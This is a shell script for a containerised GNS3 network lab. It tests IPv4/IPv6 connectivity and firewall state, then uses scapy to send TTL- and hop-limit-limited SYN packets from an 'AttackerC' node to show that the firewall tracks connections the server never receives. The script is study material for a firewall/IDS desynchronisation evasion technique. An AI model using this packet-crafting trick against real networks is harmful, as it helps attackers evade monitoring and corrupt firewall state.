#!/bin/sh
# Phantom Lab full verification: IPv4 + IPv6, connectivity, firewall, and desync (Steps 7-8)
OUT=/opt/gns3/phantom-results-$(date +%Y%m%d-%H%M%S).txt
exec > "$OUT" 2>&1
n() { docker ps --format '{{.Names}}' | grep -m1 "GNS3\.$1\."; }
CLIENT=$(n Client); FW=$(n FW); R2=$(n R2); SERVER=$(n Server); ATTC=$(n AttackerC)

echo "==================================================================="
echo " Phantom Lab - full test results"
echo " Date : $(date -u '+%Y-%m-%d %H:%M:%S') UTC"
echo " Host : $(hostname)   kernel $(uname -r)"
echo " Path : Client -> R1 -> FW -> R2 -> Server"
echo "==================================================================="
echo
echo "Running nodes:"
docker ps --format '{{.Names}}' | sort
echo

echo "===================== 1. CONNECTIVITY ============================="
echo "--- IPv4  Client -> Server (10.0.4.2) ---"
docker exec "$CLIENT" ping -c3 10.0.4.2
echo
echo "--- IPv6  Client -> Server (fd00:4::2) ---"
docker exec "$CLIENT" ping -6 -c3 fd00:4::2
echo
echo "--- Hop path (traceroute, IPv4) ---"
docker exec "$CLIENT" traceroute -n -q1 -m 6 10.0.4.2 2>/dev/null
echo

echo "===================== 2. FIREWALL (FW) ============================"
docker exec "$FW" nft list ruleset
echo

echo "===================== 3. STEP 7: LEGIT TRAFFIC ===================="
echo "--- IPv4 HTTP Client -> Server ---"
docker exec "$CLIENT" python3 -c "import urllib.request; print('HTTP', urllib.request.urlopen('http://10.0.4.2/', timeout=5).status)"
echo "--- IPv6 HTTP Client -> Server ---"
docker exec "$CLIENT" python3 -c "import urllib.request; print('HTTP', urllib.request.urlopen('http://[fd00:4::2]/', timeout=5).status)"
echo
echo "--- FW conntrack IPv4 (expect [ASSURED] to 10.0.4.2:80) ---"
docker exec "$FW" conntrack -L 2>/dev/null
echo "--- FW conntrack IPv6 (expect [ASSURED] to fd00:4::2:80) ---"
docker exec "$FW" conntrack -L -f ipv6 2>/dev/null
echo

echo "===================== 4. STEP 8: DESYNC (IPv4) ===================="
echo "Craft: TTL=3 SYN from AttackerC, sport=40001, dst 10.0.4.2:80"
docker exec "$ATTC" python3 -c "from scapy.all import *; send(IP(dst='10.0.4.2',ttl=3)/TCP(sport=40001,dport=80,flags='S'))"
sleep 1
echo "--- FW conntrack: crafted flow? (expect SYN_SENT [UNREPLIED] sport=40001) ---"
docker exec "$FW" conntrack -L 2>/dev/null | grep 40001 || echo "NONE on FW"
echo "--- Server: knows about 40001? (expect NONE) ---"
docker exec "$SERVER" ss -tan | grep 40001 || echo "NONE on Server"
echo

echo "===================== 5. STEP 8: DESYNC (IPv6) ===================="
echo "Craft: hop-limit=3 SYN from AttackerC, sport=40002, dst [fd00:4::2]:80"
docker exec "$ATTC" python3 -c "from scapy.all import *; send(IPv6(dst='fd00:4::2',hlim=3)/TCP(sport=40002,dport=80,flags='S'))"
sleep 1
echo "--- FW conntrack IPv6: crafted flow? (expect SYN_SENT [UNREPLIED] sport=40002) ---"
docker exec "$FW" conntrack -L -f ipv6 2>/dev/null | grep 40002 || echo "NONE on FW"
echo "--- Server: knows about 40002? (expect NONE) ---"
docker exec "$SERVER" ss -tan | grep 40002 || echo "NONE on Server"
echo

echo "===================== RESULT ======================================"
echo "Each router decrements TTL (IPv4) / hop-limit (IPv6) by 1."
echo "A value of 3 from AttackerC is tracked by the FW, then expires at R2,"
echo "one hop before the Server. The FW holds state for a connection the"
echo "Server never received => firewall/IDS desynchronized from reality,"
echo "demonstrated for BOTH IPv4 (port 40001) and IPv6 (port 40002)."
echo "==================================================================="
echo "Saved to: $OUT"
